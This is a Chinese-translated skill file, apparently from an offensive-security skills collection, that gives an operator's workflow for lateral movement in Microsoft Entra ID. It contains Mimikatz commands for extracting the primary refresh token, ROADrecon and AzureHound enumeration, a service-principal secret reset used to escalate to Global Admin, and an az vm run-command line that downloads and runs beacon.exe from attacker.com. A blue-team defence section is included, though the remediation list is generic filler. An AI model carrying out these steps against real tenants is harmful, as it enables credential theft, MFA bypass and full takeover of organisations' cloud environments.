---
name: azure-ad-lateral-movement
title: Microsoft Entra ID（Azure AD）横向移动
description: 在 Microsoft Entra ID（原 Azure AD）与 Microsoft 365 环境中执行横向移动。使用本技能，借助被攻陷的用户令牌、托管标识、主刷新令牌（PRT）与应用权限（服务主体）遍历云资源，以获取全局管理员权限。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [azure, entra-id, lateral-movement, prt, bloodhound, service-principal, cloud-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-ad-lateral-movement/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Microsoft Entra ID（Azure AD）横向移动

## 使用场景
- 在攻陷用户已加入 Entra ID（或混合加入）的企业工作站并提取主刷新令牌（PRT）之后。
- 在通过鱼叉式钓鱼或撞库获得一组 Azure 凭据（用户名/密码/MFA 令牌）时。
- 在红队项目中，利用 BloodHound（AzureHound）绘制跨云应用与订阅的复杂、非显而易见的权限链时。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了相应工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：认证与令牌提取

```powershell
# 概念：Entra ID 依赖 OAuth/OIDC 令牌，而非传统的 Kerberos 票据或 NTLM 哈希。
# 企业设备上最强大的令牌是主刷新令牌（PRT），它可满足 MFA 要求。

# 1. 设备沦陷（提取 PRT）
# 在已攻陷的 Windows 10/11 端点上执行 Mimikatz 或相应工具。
privilege::debug
token::elevate
sekurlsa::dpapi
# 从 CloudAP 插件缓存中提取 PRT...

# 2. 重新认证（ROADtools）
# 将窃取的 PRT 导入 ROADtools，或使用 xpn 的 PRT-cookie 生成器。
# 可绕过针对该特定设备的 MFA 与条件访问。
```

### 阶段 2：侦察与图谱映射

```bash
# 概念：不了解结构就无法移动。我们使用 Azure REST API
# （经由 ROADtools）或 AzureHound 将整个租户的结构导出到图数据库。

# 1. 使用 ROADrecon 导出目录
roadrecon auth -u hacked.user@corp.com -p "Password123!"
roadrecon gather
roadrecon plugin gui # 打开本地 Web 界面，浏览所有用户、组、设备与服务主体。

# 2. 使用 BloodHound（AzureHound）映射攻击路径
azurehound -u "hacked.user@corp.com" -p "Password123!" --tenant "corp.onmicrosoft.com" list -o azure_data.json
# 将 JSON 上传到 BloodHound GUI。

# 3. 分析图谱：
# 定位如下路径：`HackedUser` -> `[MemberOf]` -> `IT_Helpdesk Group` -> `[Owns]` -> `Service Principal A` -> `[Has Role]` -> `Contributor on Subscription X`...
```

### 阶段 3：利用服务主体（应用注册）

```bash
# 概念：服务主体（企业应用）是 Azure 的“服务账户”。
# 如果普通用户拥有向高权限服务主体添加凭据的权限，
# 他们就能以该应用的身份登录并提升权限。

# 场景：你发现 `HackedUser` 是 `Backup-App` 应用注册的“所有者”。
# BloodHound 显示 `Backup-App` 拥有“全局管理员”目录角色。

# 1. 使用 Azure CLI 或 ROADtools 为该高权限应用添加密钥：
az ad app credential reset --id <Backup-App-Object-ID> --append
# 输出返回新的应用密码/密钥。

# 2. 以该应用（服务主体）身份登录：
az login --service-principal -u <Backup-App-Client-ID> -p <The-New-Secret> --tenant <Tenant-ID>

# 你现在正以该应用的身份操作。由于该应用是全局管理员，你掌控了该 Azure 租户。
```

### 阶段 4：Azure 资源管理器（ARM）横向移动（Run Command）

```bash
# 概念：如果你对某个 Azure 订阅或 Azure 虚拟机（VM）拥有 'Contributor' 权限，
# 你就可以从互联网门户在 VM 内执行 SYSTEM 级命令，绕过 RDP/SSH 防火墙。

# 1. 被攻陷的用户在 `Web-Server-01` 上拥有 Contributor 角色。
# 2. 调用 Azure 的 "Run Command" 功能。
az vm run-command invoke \
    --command-id RunPowerShellScript \
    --name Web-Server-01 \
    --resource-group Production-Web \
    --scripts "Invoke-WebRequest -Uri http://attacker.com/beacon.exe -OutFile C:\windows\temp\b.exe; Start-Process C:\windows\temp\b.exe"

# 3. 达成代码执行。你已从云控制平面横向移动到下层 IaaS 操作系统。
# 注意：如果 `Web-Server-01` 附加了“托管标识”，你可以从你的 beacon 通过 IMDS（`169.254.169.254`）提取其云令牌，以新身份重新升级回云端！
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Compromise Entra User/Device] --> B{Can we extract PRT?}
    B -->|Yes| C[Bypass MFA Conditional Access]
    B -->|No| D[Use standard creds / phished token]
    C --> E[Execute AzureHound / ROADtools]
    D --> E
    E --> F{Analyze Attack Graph}
    F --> G[Owns Service Principal/App?]
    F --> H[Contributor on Virtual Machine?]
    G --> I[Reset App Secret -> Login as App -> Elevate to Global Admin]
    H --> J[Execute `az vm run-command` -> Gain SYSTEM shell -> Extract Managed Identity]
```

## 🔵 蓝队检测与防御
- **分层管理模式**：严格隔离全局管理员与特权云角色。这些账户绝不能用于日常邮件/网页浏览，且只能从专用、高度安全特权访问工作站（PAW）登录，以防 PRT 被窃取。
- **持续访问评估（CAE）**：启用 Microsoft CAE。若检测到异常活动（例如令牌来自全新 IP 地址、用户密码被重置），CAE 会立即吊销所有活动访问令牌，强制立即重新认证。
- **监控高风险操作**：主动监控 Microsoft Sentinel/Log Analytics，关注向应用注册/服务主体添加新密钥或证书的操作（`Add service principal credentials`），尤其是由非管理员身份执行时。
- **限制 Run Command**：使用自定义 RBAC 定义，从标准 Contributor 角色中移除 `Microsoft.Compute/virtualMachines/runCommand/action`，严格限定为专用基础设施部署流水线使用。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Entra ID | 微软基于云的身份与访问管理服务（原称 Azure Active Directory） |
| PRT | 主刷新令牌（Primary Refresh Token）；Entra ID 在 Windows、macOS、iOS、Android 与 Linux 上认证的核心工件。它签发给已注册设备，可满足 MFA，并作为云应用的 SSO 令牌 |
| 服务主体（Service Principal） | 为应用、托管服务与自动化工具创建的、用于安全访问 Azure 资源的身份（相当于云端的域服务账户） |
| AzureHound | 面向 Azure 的 BloodHound 数据收集器，查询 Microsoft Graph API 以映射关系与权限 |

## 输出格式
```
红队目标报告：横向移动至 Azure 全局管理员
=========================================================================
战术：权限提升与横向移动（T1098、T1078）
严重程度：严重（CVSS 10.0）
目标：Microsoft Entra ID 生产租户

描述：
一次成功的钓鱼活动获取了 `jdoe@company.com` 的标准用户凭据。虽然 `jdoe` 没有直接的云管理角色，但对 Entra ID 图谱的 AzureHound 分析揭示了一条复杂的横向移动路径。

被攻陷的身份被指定为遗留 `Finance-Reporting-API` 应用注册的“所有者”。该应用注册此前已被授予 `Privileged Role Administrator` 这一高权限 Azure AD 目录角色。

通过使用 ROADtools 向该应用添加一个新的、由攻击者控制的客户端密钥，红队以服务主体身份完成了认证。借助 `Privileged Role Administrator` 能力，红队为自己分配了整个租户范围内的全局管理员权限。

复现步骤：
1. 使用被攻陷的 `jdoe` 凭据进行认证。
2. 查询 Graph API 以定位所拥有的应用：
   `roadrecon gather`
3. 为 `Finance-Reporting-API` 应用 ID 生成并追加新的客户端密钥。
4. 使用服务主体 ID 与新密钥通过 Azure CLI 认证。
5. 执行内部目录更新，为攻击者账户分配全局管理员角色。

影响：
对 Microsoft 365 与 Azure 基础设施环境的完全、无处不在的控制。具备更改 Exchange 邮箱、终止虚拟机或导出企业数据库的完整能力。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化处理与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Dirjan, Dirk-jan：[ROADtools - The Azure AD exploration framework](https://github.com/dirkjanm/ROADtools)
- BloodHound Enterprise：[AzureHound](https://bloodhoundenterprise.io/)
- Microsoft：[Securing Azure Active Directory](https://learn.microsoft.com/en-us/azure/active-directory/fundamentals/concept-fundamentals-security-guidance)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-ad-lateral-movement/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
